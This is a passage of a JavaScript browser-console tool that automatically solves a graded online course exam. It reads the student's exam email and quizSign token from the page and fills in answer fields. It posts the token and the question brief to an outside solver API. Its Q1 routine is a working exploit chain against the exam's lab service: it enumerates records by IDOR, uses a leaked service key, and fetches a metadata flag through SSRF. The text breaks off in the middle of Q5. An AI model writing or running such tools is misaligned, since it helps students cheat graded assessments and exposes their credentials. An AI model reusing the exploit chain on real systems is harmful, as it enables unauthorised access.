// GA8 Console Solver v2 — paste into browser console on the exam page
// https://exam.sanand.workers.dev/tds-2026-09-ga8
// Auto-extracts everything: email, quizSign, attest_key, question data
// Uses the live API at HF Space for hosted services (Q6/Q7/Q8/Q9)

(async () => {
  "use strict";

  const API_BASE = "https://23f1000805-tds-roe-solver-api-t12026.hf.space/t3ga8";
  const VERSION = "3.9.2";

  // ─── Helpers ───
  const $ = (sel) => document.querySelector(sel);
  const $$ = (sel) => [...document.querySelectorAll(sel)];
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

  function log(msg, type = "info") {
    const colors = { info: "#6cf", warn: "#fc6", error: "#f66", success: "#6f6" };
    console.log(`%c[GA8] ${msg}`, `color:${colors[type] || "#fff"};font-weight:bold`);
  }

  // ─── Auto-extract user credentials from the exam page ───
  function getUser() {
    if (window._ga8User) return window._ga8User;

    let email, quizSign;

    // 1. URL params
    const params = new URLSearchParams(location.search);
    email = params.get("email");
    quizSign = params.get("quizSign");

    // 2. Page links containing quizSign (exam renders "Begin engagement" etc.)
    if (!email || !quizSign) {
      for (const a of document.querySelectorAll('a[href*="quizSign"]')) {
        try {
          const u = new URL(a.href, location.origin);
          email = email || u.searchParams.get("email");
          quizSign = quizSign || u.searchParams.get("quizSign");
          if (email && quizSign) break;
        } catch {}
      }
    }

    // 3. Pre/code elements (curl commands, etc.)
    if (!email || !quizSign) {
      for (const el of document.querySelectorAll("pre, code")) {
        const m = (el.textContent || "").match(/email=([^\s&"']+).*?quizSign=([^\s&"']+)/);
        if (m) { email = decodeURIComponent(m[1]); quizSign = decodeURIComponent(m[2]); break; }
      }
    }

    // 4. Anywhere in page HTML
    if (!email || !quizSign) {
      const m = document.body.innerHTML.match(/email=([^&\s"'<>]+)(?:&amp;|&)quizSign=([^&\s"'<>]+)/);
      if (m) { email = decodeURIComponent(m[1]); quizSign = decodeURIComponent(m[2].replace(/&amp;/g, "&")); }
    }

    // 5. Fallback: prompt
    if (!email || !quizSign) {
      log("Could not auto-detect credentials from page. Manual entry needed.", "warn");
      email = email || prompt("Enter your exam email:");
      quizSign = quizSign || prompt("Paste your quizSign (from exam page URL or question links):");
    }

    if (!email || !quizSign) throw new Error("Need email & quizSign. Open this from the exam page.");

    window._ga8User = { email, quizSign };
    log(`User: ${email}`, "success");
    return { email, quizSign };
  }

  // ─── Robust fetch with retry ───
  async function fetchJSON(url, opts = {}, retries = 2) {
    for (let attempt = 0; attempt <= retries; attempt++) {
      try {
        const r = await fetch(url, opts);
        const ct = r.headers.get("content-type") || "";
        if (!ct.includes("json")) {
          const txt = await r.text();
          if (attempt < retries) { await sleep(1000); continue; }
          throw new Error(`Expected JSON, got ${ct.split(";")[0]}: ${txt.substring(0, 150)}`);
        }
        const j = await r.json();
        if (!r.ok) {
          const msg = j.error || j.message || j.detail || `HTTP ${r.status}`;
          if (r.status >= 500 && attempt < retries) { await sleep(1000 * (attempt + 1)); continue; }
          throw new Error(msg);
        }
        return j;
      } catch (e) {
        if (e.message.includes("Expected JSON") || e.message.includes("HTTP")) throw e;
        if (attempt >= retries) throw e;
        await sleep(1000 * (attempt + 1));
      }
    }
  }

  function setAnswer(questionId, value) {
    const el = document.getElementById(questionId);
    if (!el) { log(`Field ${questionId} not found on page`, "warn"); return false; }
    const val = typeof value === "string" ? value : JSON.stringify(value);
    el.value = val;
    el.dispatchEvent(new Event("input", { bubbles: true }));
    el.dispatchEvent(new Event("change", { bubbles: true }));
    log(`Set ${questionId} = ${val.substring(0, 100)}${val.length > 100 ? "..." : ""}`, "success");
    return true;
  }

  // ─── Startup: pre-fetch all important data ───
  const _cache = {};
  async function prefetch(user) {
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    log("Pre-fetching exam data...");

    const fetches = [
      // Per-service attest keys (each Q6/Q7/Q8 has its OWN key!)
      fetchJSON(`/questionData?${qs}&questionId=q-durable-resume-server`).then(d => {
        if (d.attest_key) _cache.attest_key_q6 = d.attest_key;
      }).catch(() => {}),
      fetchJSON(`/questionData?${qs}&questionId=q-merkle-vault-server`).then(d => {
        if (d.attest_key) _cache.attest_key_q7 = d.attest_key;
      }).catch(() => {}),
      fetchJSON(`/questionData?${qs}&questionId=q-codebreaker-server`).then(d => {
        if (d.attest_key) _cache.attest_key_q8 = d.attest_key;
      }).catch(() => {}),
      // Q10 characters
      fetchJSON(`/questionData?${qs}&questionId=q-tiniest-brain-server`).then(d => {
        _cache.q10 = d;
      }).catch(() => {}),
      // Q4 formal brief
      fetchJSON(`/formal/?${qs}`).then(d => {
        _cache.q4 = d;
      }).catch(() => {}),
      // Q5 spec brief
      fetchJSON(`/spec/?${qs}`).then(d => {
        _cache.q5 = d;
      }).catch(() => {}),
    ];

    await Promise.allSettled(fetches);

    // Try to pick up AI Pipe token if the exam page already cached it
    if (globalThis.aiPipeToken) _cache.aiPipeToken = globalThis.aiPipeToken;

    const found = [];
    const keyCount = [_cache.attest_key_q6, _cache.attest_key_q7, _cache.attest_key_q8].filter(Boolean).length;
    if (keyCount) found.push(`${keyCount} attest keys`);
    if (_cache.q10?.characters) found.push(`Q10 chars=${_cache.q10.characters}`);
    if (_cache.q4?.data) found.push("Q4 brief");
    if (_cache.q5?.settings) found.push(`Q5 settings(${_cache.q5.settings.length})`);
    if (_cache.aiPipeToken) found.push("AI Pipe token");
    log(`Pre-fetched: ${found.length ? found.join(", ") : "none (try opening questions first)"}`, found.length ? "success" : "warn");
  }

  // ─── Deep object search helper ───
  function deepFind(obj, key) {
    if (!obj || typeof obj !== "object") return undefined;
    if (key in obj) return obj[key];
    for (const v of Object.values(obj)) {
      const found = deepFind(v, key);
      if (found !== undefined) return found;
    }
    return undefined;
  }

  // ─── Find an array of account-like objects anywhere in a response ───
  function findStaffArray(obj) {
    if (!obj || typeof obj !== "object") return null;
    for (const v of Object.values(obj)) {
      if (Array.isArray(v) && v.length && typeof v[0] === "object" &&
          v.some(e => e && (e.vendor_ref || e.vendorRef || e.ref || e.kid || e.key_id))) {
        return v;
      }
    }
    for (const v of Object.values(obj)) {
      if (v && typeof v === "object") {
        const found = findStaffArray(v);
        if (found) return found;
      }
    }
    return null;
  }

  // ─── Q1: Burn Notice — IDOR → access control → SSRF chain ───
  async function solveQ1(user) {
    log("Q1: Starting burn engagement...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;

    // Step 1: Start engagement — the brief itself carries the staff_block
    let data = await fetchJSON(`/burn/?${qs}`);
    log(`Q1: Brief keys: ${Object.keys(data).join(", ")}`);
    let session = deepFind(data, "session") || deepFind(data, "session_token") || deepFind(data, "token");
    const briefRef = deepFind(data, "authorized_vendor_ref") || deepFind(data, "vendor_ref");
    if (!briefRef) {
      log(`Q1: Brief: ${JSON.stringify(data).substring(0, 800)}`, "warn");
      throw new Error("Q1: No authorized_vendor_ref in brief — see logged structure");
    }
    log(`Q1: authorized_vendor_ref=${briefRef}`);

    // staff_block is a DESCRIPTOR: staff orders are scattered across a per-learner
    // id range [starts_at, starts_at + spans]. Enumerate that range via IDOR.
    const sb = data.staff_block || data.staffBlock || {};
    const startAt = Number(sb.starts_at ?? sb.startsAt ?? sb.start ?? 0);
    const spans = Number(sb.spans ?? sb.span ?? sb.count ?? 400);
    if (!startAt) {
      log(`Q1: No staff_block.starts_at — brief: ${JSON.stringify(data).substring(0, 800)}`, "warn");
      throw new Error("Q1: Missing staff_block range in brief");
    }
    log(`Q1: scanning staff orders ${startAt}..${startAt + spans} (IDOR)`);

    let adminOrderId = null, serviceKid = null;
    const matchAcct = (acct) =>
      acct && (acct.vendor_ref || acct.vendorRef || acct.ref) === briefRef;
    const kidOf = (acct) =>
      acct.kid || acct.key_id || acct.keyId || acct.service_kid || acct.svc_kid;

    // Scan the range in parallel batches. Reading orders is safe reconnaissance;
    // we only verify vendor_ref before USING a key, so scanning cannot taint.
    const ids = [];
    for (let k = startAt; k <= startAt + spans; k++) ids.push(k);
    const BATCH = 15;
    let loggedRaw = false;
    for (let b = 0; b < ids.length && !serviceKid; b += BATCH) {
      const slice = ids.slice(b, b + BATCH);
      const orders = await Promise.all(slice.map((id) =>
        fetchJSON(`/burn/orders?id=${id}&session=${encodeURIComponent(session || "")}&${qs}`, {}, 0)
          .then((o) => ({ id, o })).catch(() => null)
      ));
      for (const res of orders) {
        if (!res || !res.o) continue;
        const order = res.o;
        if (!loggedRaw) {
          log(`Q1: sample staff order ${res.id}: ${JSON.stringify(order).substring(0, 300)}`);
          loggedRaw = true;
        }
        // The staff order may hold one account or a small array of them.
        let accts = findStaffArray(order);
        if (!accts) {
          const direct = deepFind(order, "staff") || deepFind(order, "service_account") ||
                         deepFind(order, "account");
          accts = Array.isArray(direct) ? direct : (direct ? [direct] : [order]);
        }
        for (const acct of accts) {
          if (matchAcct(acct)) {
            adminOrderId = res.id;
            serviceKid = kidOf(acct);
            log(`Q1: MATCH order=${res.id}, kid=${serviceKid}`, "success");
            break;
          }
        }
        if (serviceKid) break;
      }
    }

    if (!serviceKid) throw new Error("Q1: No account matched the authorized vendor_ref in the staff range — see sample order log");

    // The session is STATEFUL: the server tracks which step you are on. The
    // parallel scan discarded the per-read sessions, so re-read the admin order
    // sequentially to obtain a session that encodes "service key found".
    const confirm = await fetchJSON(
      `/burn/orders?id=${adminOrderId}&session=${encodeURIComponent(session || "")}&${qs}`);
    session = deepFind(confirm, "session") || session;
    // Re-extract the kid from the confirmed order (authoritative).
    {
      let accts = findStaffArray(confirm);
      if (!accts) {
        const direct = deepFind(confirm, "staff") || deepFind(confirm, "service_account") || deepFind(confirm, "account");
        accts = Array.isArray(direct) ? direct : (direct ? [direct] : [confirm]);
      }
      const m = accts.find(matchAcct);
      if (m) serviceKid = kidOf(m) || serviceKid;
    }
    log(`Q1: confirmed order ${adminOrderId}, session refreshed`);

    // Step 3: Access internal service with kid (threaded session)
    const internal = await fetchJSON(
      `/burn/internal?kid=${encodeURIComponent(serviceKid)}&session=${encodeURIComponent(session || "")}&${qs}`);
    session = deepFind(internal, "session") || session;
    // The runbook leaks the metadata target. It may be a bare host or a full
    // URL (e.g. doc.internal_metadata = "http://metadata-xxxx.svc.internal/flag").
    let metaRaw = deepFind(internal, "internal_metadata") || deepFind(internal, "internal_metadata_url") ||
      deepFind(internal, "metadata_host") || deepFind(internal, "metadataHost") ||
      deepFind(internal, "metadata_url") || deepFind(internal, "host");
    if (!metaRaw) {
      // Last resort: scan the whole runbook text for a metadata-*.svc.internal host.
      const m = JSON.stringify(internal).match(/https?:\/\/[^"'\s]*metadata[^"'\s]*|metadata-[a-z0-9]+\.svc\.internal[^"'\s]*/i);
      if (m) metaRaw = m[0];
    }
    if (!metaRaw) {
      log(`Q1: internal: ${JSON.stringify(internal).substring(0, 500)}`, "warn");
      throw new Error("Q1: No metadata target in internal runbook");
    }
    // Normalise: build the fetch URL and derive the bare host for the answer.
    let metaUrl, metadataHost;
    if (/^https?:\/\//i.test(metaRaw)) {
      metaUrl = metaRaw;
      try { metadataHost = new URL(metaRaw).host; } catch (e) { metadataHost = metaRaw.replace(/^https?:\/\//, "").split("/")[0]; }
      if (!/\/flag\b/.test(metaUrl)) metaUrl = metaUrl.replace(/\/+$/, "") + "/flag";
    } else {
      metadataHost = metaRaw.replace(/^https?:\/\//, "").split("/")[0];
      metaUrl = `http://${metadataHost}/flag`;
    }
    log(`Q1: metadata_host=${metadataHost} (fetch ${metaUrl})`);

    // Step 4: SSRF — fetch flag from the internal metadata host
    const ssrf = await fetchJSON(
      `/burn/fetch?url=${encodeURIComponent(metaUrl)}&session=${encodeURIComponent(session || "")}&${qs}`);
    const flag = deepFind(ssrf, "flag") || deepFind(ssrf, "FLAG");
    if (!flag) {
      log(`Q1: SSRF response: ${JSON.stringify(ssrf).substring(0, 400)}`, "warn");
      throw new Error("Q1: No flag from SSRF — see logged response");
    }
    log(`Q1: flag=${flag}`, "success");

    return { admin_order_id: adminOrderId, service_kid: serviceKid, metadata_host: metadataHost, flag };
  }

  // ─── Q2: Phish Desk — classify phishing emails (API-only, dynamic) ───
  async function solveQ2(user) {
    log("Q2: Fetching desk info...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    const info = await fetchJSON(`/phish/?${qs}`);
    log(`Q2: Keys: ${Object.keys(info).join(", ")}`);

    // Discover the inbox endpoint from the `endpoints` field (dynamic)
    const endpoints = info.endpoints || {};
    log(`Q2: endpoints = ${JSON.stringify(endpoints)}`);
    let inboxUrl = endpoints.inbox || endpoints.messages || endpoints.list ||
      endpoints.fetch || endpoints.emails;
    // If endpoints holds URL-ish strings, pick the first that mentions inbox/message
    if (!inboxUrl) {
      for (const v of Object.values(endpoints)) {
        if (typeof v === "string" && /inbox|message|mail|fetch|list/i.test(v)) { inboxUrl = v; break; }
      }
    }
    if (!inboxUrl) inboxUrl = "/phish/inbox";
    // Normalise to same-origin path and attach auth
    if (!/^https?:/i.test(inboxUrl)) inboxUrl = inboxUrl.startsWith("/") ? inboxUrl : "/" + inboxUrl;
    const inboxFull = inboxUrl + (inboxUrl.includes("?") ? "&" : "?") + qs;
    log(`Q2: Fetching inbox: ${inboxUrl}`);

    const inbox = await fetchJSON(inboxFull);
    const messages = inbox.messages || inbox.emails || inbox.inbox || inbox.items ||
      (Array.isArray(inbox) ? inbox : []);
    if (!messages.length) {
      log(`Q2: Inbox response: ${JSON.stringify(inbox).substring(0, 400)}`, "warn");
      throw new Error("Q2: No messages in inbox");
    }
    log(`Q2: ${messages.length} messages. First: ${JSON.stringify(messages[0]).substring(0, 400)}`);
    log(`Q2: indicators = ${JSON.stringify(info.indicators)}`);
    log(`Q2: answer_format = ${JSON.stringify(info.answer_format)}`);

    // Verdict vocabulary from answer_format/rules when present
    const fmt = JSON.stringify(info.answer_format || "") + JSON.stringify(info.rules || "") +
                JSON.stringify(info.indicators || "");
    const PHISH = /"?phish"?/i.test(fmt) ? "phish" : "phishing";
    const LEGIT = /"?legit"?/i.test(fmt) ? "legit" : /"?safe"?/i.test(fmt) ? "safe" : "legitimate";

    // Indicator vocabulary MUST match the exam's exact tokens. Resolve each
    // logical signal to the real token from info.indicators (fallback to the
    // documented GA8 set), so we never emit "clean"/"auth_fail" etc.
    const IND = Array.isArray(info.indicators) && info.indicators.length ? info.indicators :
      ["legitimate", "dmarc_fail", "spf_softfail", "reply_to_mismatch", "display_name_spoof", "lookalike_link"];
    const pick = (...cands) => {
      for (const c of cands) {
        const hit = IND.find((x) => String(x).toLowerCase() === c.toLowerCase());
        if (hit) return hit;
      }
      for (const c of cands) {
        const hit = IND.find((x) => String(x).toLowerCase().includes(c.toLowerCase()));
        if (hit) return hit;
      }
      return cands[cands.length - 1];
    };
    const I_LEGIT = pick("legitimate", "legit", "clean", "none", "ok");
    const I_DMARC = pick("dmarc_fail", "dmarc");
    const I_SPF = pick("spf_softfail", "spf_fail", "spf");
    const I_REPLY = pick("reply_to_mismatch", "reply_to_spoof", "reply_to");
    const I_DISPLAY = pick("display_name_spoof", "display_name", "lookalike_name");
    const I_LOOKALIKE = pick("lookalike_link", "lookalike", "link_spoof");

    // Extract the domain from a header like: "Amazon" <service@amazon.in>
    const domainOf = (addr) => {
      if (!addr) return "";
      const m = String(addr).match(/<([^>]+)>/);
      const email = (m ? m[1] : String(addr)).trim().toLowerCase();
      const at = email.lastIndexOf("@");
      return at >= 0 ? email.slice(at + 1).replace(/[>\s]/g, "") : "";
    };
    const regDomain = (d) => d.split(".").slice(-2).join("."); // crude eTLD+1

    // Core second-level label: "swiggy.in" -> "swiggy".
    const coreLabel = (regdom) => {
      const p = String(regdom || "").toLowerCase().split(".");
      return p.length >= 2 ? p[p.length - 2] : (p[0] || "");
    };
    // Bounded Levenshtein distance (for typosquat detection).
    const lev = (a, b) => {
      a = a || ""; b = b || "";
      const m = a.length, n = b.length;
      if (Math.abs(m - n) > 4) return 99;
      const dp = Array.from({ length: m + 1 }, (_, i) => { const row = new Array(n + 1).fill(0); row[0] = i; return row; });
      for (let j = 0; j <= n; j++) dp[0][j] = j;
      for (let i = 1; i <= m; i++)
        for (let j = 1; j <= n; j++)
          dp[i][j] = Math.min(dp[i - 1][j] + 1, dp[i][j - 1] + 1, dp[i - 1][j - 1] + (a[i - 1] === b[j - 1] ? 0 : 1));
      return dp[m][n];
    };
    // A lookalike link *resembles* the brand domain but is not it — a typosquat,
    // added words, or a different TLD on the same name. A legit mail that links to
    // an unrelated domain (ESP, CDN, redirect) does NOT resemble the brand, so it
    // is left alone. This avoids false-positive flips of genuine LEGIT messages.
    const isLookalike = (linkDom, brandDom) => {
      const L = regDomain(String(linkDom || "")), B = regDomain(String(brandDom || ""));
      if (!L || !B || L === B) return false;          // same registrable domain = legit
      const lc = coreLabel(L), bc = coreLabel(B);
      if (!lc || !bc || bc.length < 4) return false;  // need a distinctive brand core
      const linkFlat = String(linkDom).toLowerCase().replace(/[^a-z0-9]/g, "");
      if (linkFlat.includes(bc)) return true;          // swiggy-secure.xyz, swiggysupport.com
      if (lc === bc) return true;                      // swiggy.net vs swiggy.in (TLD swap)
      const d = lev(lc, bc);                           // sw1ggy / swiggi / amaz0n
      if (d > 0 && d <= 2) return true;
      // homoglyph/near match on the longer core even with a word appended
      if (lc.includes(bc.slice(0, Math.max(4, bc.length - 1)))) return true;
      return false;
    };

    const results = [];
    messages.forEach((m, idx) => {
      const i = (m.i !== undefined) ? m.i : (m.id !== undefined ? m.id : idx);
      const ar = m.authentication_results || m.auth || m.authentication || {};
      const spf = String(ar.spf ?? m.spf ?? "").toLowerCase();
      const dkim = String(ar.dkim ?? m.dkim ?? "").toLowerCase();
      const dmarc = String(ar.dmarc ?? m.dmarc ?? "").toLowerCase();

      const fromDom = domainOf(m.from || m.sender || m.from_addr);
      const replyDom = domainOf(m.reply_to || m.replyTo);
      const returnDom = domainOf(m.return_path || m.returnPath);
      const claimedDom = (m.claimed_brand_domain || m.claimedBrandDomain || "").toLowerCase();

      let verdict = LEGIT;
      let indicator = I_LEGIT;

      // Priority order of signals, each mapped to the exam's exact token.
      // 1. DMARC failure (strongest authentication signal).
      if (/fail/.test(dmarc)) {
        verdict = PHISH; indicator = I_DMARC;
      }
      // 2. SPF softfail / fail (DKIM failure also rolls up here).
      else if (/softfail|soft/.test(spf) || /\bfail\b/.test(spf) || /none|temperror|permerror/.test(spf) ||
               /\bfail\b/.test(dkim)) {
        verdict = PHISH; indicator = I_SPF;
      }
      // 3. Display-name spoof: claimed brand domain != actual sending domain.
      else if (claimedDom && fromDom && regDomain(claimedDom) !== regDomain(fromDom)) {
        verdict = PHISH; indicator = I_DISPLAY;
      }
      // 4. Reply-To points to a different registrable domain than From.
      else if (replyDom && fromDom && regDomain(replyDom) !== regDomain(fromDom)) {
        verdict = PHISH; indicator = I_REPLY;
      }
      // (return-path divergence is common for legit ESPs — not a scored signal — so ignored.)

      results.push({ i, verdict, indicator, _claimed: claimedDom, _from: fromDom });
    });

    // ── Lookalike-link detection: OCR the link images (the CV step). Only
    // re-examine messages still marked LEGIT so we never flip a correct phish.
    // Free, client-side (Tesseract.js); degrades gracefully if it can't load.
    const linkTmpl = endpoints.link_image || endpoints.link || endpoints.linkImage || "";
    const stillLegit = results.filter((r) => r.verdict === LEGIT);
    if (linkTmpl && stillLegit.length) {
      let worker = null;
      // Resolve createWorker across the different shapes the CDN bundles use:
      // some expose it as a named export, some only under `.default`, and the
      // UMD build sets window.Tesseract.
      const resolveCW = (m) =>
        (m && typeof m.createWorker === "function" && m.createWorker) ||
        (m && m.default && typeof m.default.createWorker === "function" && m.default.createWorker) ||
        (typeof window !== "undefined" && window.Tesseract && window.Tesseract.createWorker) ||
        null;
      const CDN_URLS = [
        "https://cdn.jsdelivr.net/npm/tesseract.js@5.1.1/dist/tesseract.esm.min.js",
        "https://unpkg.com/tesseract.js@5.1.1/dist/tesseract.esm.min.js",
        "https://esm.sh/tesseract.js@5.1.1",
      ];
      try {
        log(`Q2: loading OCR to inspect ${stillLegit.length} link image(s)...`);
        let createWorker = null, lastErr = "";
        for (const url of CDN_URLS) {
          try {
            const mod = await import(url);
            createWorker = resolveCW(mod);
            if (createWorker) break;
            lastErr = "createWorker not found in module (keys: " + Object.keys(mod || {}).join(",") + ")";
          } catch (e) { lastErr = e.message; }
        }
        if (!createWorker) throw new Error(lastErr || "no OCR export");
        worker = await createWorker("eng");
      } catch (e) {
        log(`Q2: OCR unavailable (${e.message}) — lookalike cases left as legit`, "warn");
      }
      if (worker) {
        const buildLinkUrl = (i) => {
          let u = String(linkTmpl).replace(/%3C|<\s*/gi, "<").replace("<index>", i).replace("<i>", i).replace("%3E", "");
          if (!u.includes(i)) u = linkTmpl.replace(/<[^>]*>/, i); // fallback for odd placeholders
          if (!/^https?:/i.test(u)) u = u.startsWith("/") ? u : "/" + u;
          return u;
        };
        const ocrDomain = async (i) => {
          try {
            const blob = await fetch(buildLinkUrl(i)).then((r) => r.blob());
            const { data: { text } } = await worker.recognize(blob);
            const clean = String(text).toLowerCase().replace(/[\s|]+/g, "");
            const m = clean.match(/(?:https?:\/\/)?((?:[a-z0-9][a-z0-9\-]*\.)+[a-z]{2,})/);
            return m ? m[1].replace(/\.$/, "") : "";
          } catch (e) { return ""; }
        };
        for (const r of stillLegit) {
          const dom = await ocrDomain(r.i);
          if (!dom) continue;
          const brand = r._claimed || r._from;
          // Flip to lookalike ONLY if the OCR'd link resembles the brand domain
          // (typosquat / added words / TLD swap). Differing-but-unrelated domains
          // on a legit mail are left as legit. Must not just be a self-link to the
          // real From domain.
          const resembles = isLookalike(dom, brand) &&
                            regDomain(dom) !== regDomain(r._from || "");
          if (resembles) {
            r.verdict = PHISH; r.indicator = I_LOOKALIKE;
            log(`Q2: i=${r.i} lookalike link "${dom}" vs brand "${brand}" → phish`, "success");
          } else {
            log(`Q2: i=${r.i} link "${dom}" (brand "${brand}") — not a lookalike, legit`);
          }
        }
        try { await worker.terminate(); } catch (e) {}
      }
    }

    // Strip internal fields before returning.
    const out = results.map(({ i, verdict, indicator }) => ({ i, verdict, indicator }));
    const phishCount = out.filter(r => r.verdict === PHISH).length;
    log(`Q2: ${out.length} classified (${phishCount} ${PHISH}, ${out.length - phishCount} ${LEGIT})`, "success");
    return out;
  }

  // ─── Q3: Deep Research — walk memo chain ───
  function extractHandle(val) {
    if (!val) return "";
    if (typeof val === "string") return val;
    return val.handle || val.h || val.id || val.memo_id || JSON.stringify(val);
  }

  async function solveQ3(user) {
    log("Q3: Starting research run...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    const start = await fetchJSON(`/research/?${qs}`);
    log(`Q3: Keys: ${Object.keys(start).join(", ")}`);
    let cursor = deepFind(start, "cursor");
    const entryHandle = extractHandle(start.entry || start.entry_memo || start.entry_handle);
    const authRef = start.authorized_project_ref || deepFind(start, "authorized_project_ref");
    const budget = start.read_budget || deepFind(start, "read_budget") || 50;
    const chainLen = start.chain_length || start.hops || 6;
    log(`Q3: entry=${entryHandle?.substring(0, 16)}..., authRef=${authRef}, budget=${budget}, need=${chainLen}`);

    // Cache docs by handle so backtracking doesn't re-spend the read budget.
    const cache = {};
    let reads = 0;

    async function readDoc(handle) {
      if (cache[handle]) return cache[handle];
      if (reads >= budget) return null;
      try {
        const doc = await fetchJSON(
          `/research/doc?h=${encodeURIComponent(handle)}&cursor=${encodeURIComponent(cursor)}&${qs}`, {}, 0);
        cursor = doc.cursor || cursor;
        reads++;
        cache[handle] = doc;
        return doc;
      } catch (e) {
        return null;
      }
    }

    const memoId = (d, h) => d.memo_id || d.id || d.memo || h;
    const lineItem = (d) => d.line_item_approved || d.line_item || d.approved || 0;

    // DFS: return the full chain of docs ending at the memo with completion_token.
    async function dfs(handle, depth, visited) {
      const doc = await readDoc(handle);
      if (!doc) return null;

      // Final authorisation memo carries the completion token.
      const token = doc.completion_token || doc.completionToken;
      if (token) return [{ handle, doc }];
      if (depth >= chainLen) return null;

      // Gather matching-ref children (reading each costs a budget unit).
      const related = doc.related_memos || doc.related || doc.links || [];
      const matching = [];
      for (const rel of related) {
        if (reads >= budget) break;
        const h = extractHandle(rel);
        if (!h || visited.has(h)) continue;
        const child = await readDoc(h);
        if (!child) break;
        const ref = child.project_ref || child.projectRef || deepFind(child, "project_ref");
        if (ref === authRef) matching.push(h);
      }

      // Recurse; the brief warns multiple siblings may match but only one continues.
      for (const h of matching) {
        const sub = await dfs(h, depth + 1, new Set([...visited, handle]));
        if (sub) return [{ handle, doc }, ...sub];
      }
      return null;
    }

    const path = await dfs(entryHandle, 1, new Set());

    if (!path) {
      // Fallback: return the best partial (entry + any matching first hops) for partial credit
      log(`Q3: No complete chain within budget (reads=${reads}/${budget})`, "warn");
      const entry = cache[entryHandle];
      const partial = entry ? [entryHandle] : [];
      return {
        total: 0, decision_code: "", chain: partial.map(h => memoId(cache[h], h)),
        completion_token: "",
        _note: "Incomplete walk — ran out of matching path within budget. Retry (fresh run).",
      };
    }

    const chain = path.map(({ handle, doc }) => memoId(doc, handle));
    const total = path.reduce((s, { doc }) => s + lineItem(doc), 0);
    const final = path[path.length - 1].doc;
    const decisionCode = final.decision_code || final.decisionCode || "";
    const completionToken = final.completion_token || final.completionToken || "";

    log(`Q3: chain=${chain.length} memos, total=${total}, reads=${reads}/${budget}, token=${completionToken ? "YES" : "NO"}`, "success");
    return { total, decision_code: decisionCode, chain, completion_token: completionToken };
  }

  // ─── Q4: Formaliser's Gauntlet — constraint solver ───
  async function solveQ4(user) {
    log("Q4: Getting formal brief...");
    const data = _cache.q4 || await (async () => {
      const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
      return fetchJSON(`/formal/?${qs}`);
    })();
    log(`Q4: Brief has ${data.data?.jobs?.length || "?"} jobs, ${data.data?.machines?.length || "?"} machines`);

    // Send the brief we already fetched (same-origin) so the API solves offline
    // instead of making an unreliable server-side call to the exam host.
    try {
      log("Q4: Calling API solver (with brief)...");
      const result = await fetchJSON(`${API_BASE}/${encodeURIComponent(user.email)}/solve/q4`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          quizSign: user.quizSign,
          brief: { brief: data.brief, data: data.data, instance: data.instance },
        }),
      }, 1);
      if (result.answer && result.answer.assignment) {
        // Guarantee a reachable model_url (API builds it too, but override to be safe)
        if (!result.answer.model_url || !/\/q4\/model/.test(result.answer.model_url)) {
          result.answer.model_url = `${API_BASE}/${encodeURIComponent(user.email)}/q4/model`;
        }
        log(`Q4: Solved! Objective=${result.answer.objective}, model=${result.answer.model_url}`, "success");
        return result.answer;
      }
    } catch (e) {
      log(`Q4: API solver: ${e.message}`, "warn");
    }

    log("Q4: API solver unavailable — returning brief for manual solving", "warn");
    return { brief: data.brief, data: data.data, _note: "Run a constraint solver on this brief" };
  }

  // ─── Q5: Specification Game — interview client ───
  async function solveQ5(user) {
    log("Q5: Getting spec brief...");
    const spec = _cache.q5 || await (async () => {
      const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
      return fetchJSON(`/spec/?${qs}`);
    })();
    const settings = spec.settings || [];
    let session = spec.session || "";
    const budget = spec.ask_budget || 10;
    log(`Q5: ${settings.length} settings, budget=${budget}`);

    // Auto-detect or prompt for AI Pipe token
    let token = _cache.aiPipeToken || globalThis.aiPipeToken || "";
    if (!token) {
      token = prompt("Enter your AI Pipe token (from aipipe.org) for Q5:");
      if (token) { _cache.aiPipeToken = token; globalThis.aiPipeToken = token; }
    }
    if (!token) throw new Error("Q5 needs an AI Pipe token");

    const values = {};
    const receipts = {};          // setting -> receipt (what the exam wants)
    const allReceipts = {};       // every receipt the channel has unlocked (raw)
    let asked = 0;

    const isVague = (t) => !t || /not sure|don'?t know|whatever|i think|maybe|depends|i'?ll have to|let me check|no strong|either/i.test(t);

    function extractValue(txt) {
      if (!txt) return "";
      const t = txt.trim();
      let m = t.match(/[`"']([^`"']{1,40})[`"']/);              // quoted token
      if (m) return m[1].trim();
      m = t.match(/\bSOP\b[^.]*?\b(?:says?|specif(?:ies|y)|is|uses?|=)\s*[:\-]?\s*([A-Za-z0-9_\-\/.%]+)/i);
      if (m) return m[1].trim().replace(/[.,;]$/, "");
      m = t.match(/(?:should be|set to|use|value is|it'?s|=)\s*[:\-]?\s*([A-Za-z0-9_\-\/.%]+)/i);
      if (m) return m[1].trim().replace(/[.,;]$/, "");
      const first = t.split(/[.!?\n]/)[0].trim();
      return first.length <= 40 ? first : "";
    }

    const transcript = [];
    window._ga8Q5 = { transcript, values, receipts, allReceipts, settings };

    // Returns {reply, newReceiptKeys} where newReceiptKeys are receipts that
    // unlocked on THIS turn (so we can attribute them to the setting we asked).
    async function ask(question) {
      if (asked >= budget) return null;
      asked++;
      try {
        const reply = await fetchJSON("/specAsk", {
          method: "POST",
          headers: { "Content-Type": "application/json", Authorization: `Bearer ${token}` },
          body: JSON.stringify({ email: user.email, quizSign: user.quizSign, question, session }),
        });
        session = reply.session || session;
        const before = new Set(Object.keys(allReceipts));
        const rc = reply.receipts || reply.receipt || {};
        if (typeof rc === "object" && !Array.isArray(rc)) Object.assign(allReceipts, rc);
        else if (typeof rc === "string") allReceipts[rc] = rc;
        const newKeys = Object.keys(allReceipts).filter((k) => !before.has(k));
        const replyText = (reply.reply || reply.message || reply.answer || reply.text || "").toString();
        transcript.push({ q: question, a: replyText, newReceipts: newKeys.map((k) => [k, allReceipts[k]]) });
        log(`Q5 ↪ ${replyText.substring(0, 220)}`);
        if (newKeys.length) log(`Q5   📎 new receipt(s): ${JSON.stringify(newKeys.map((k) => [k, allReceipts[k]]))}`);
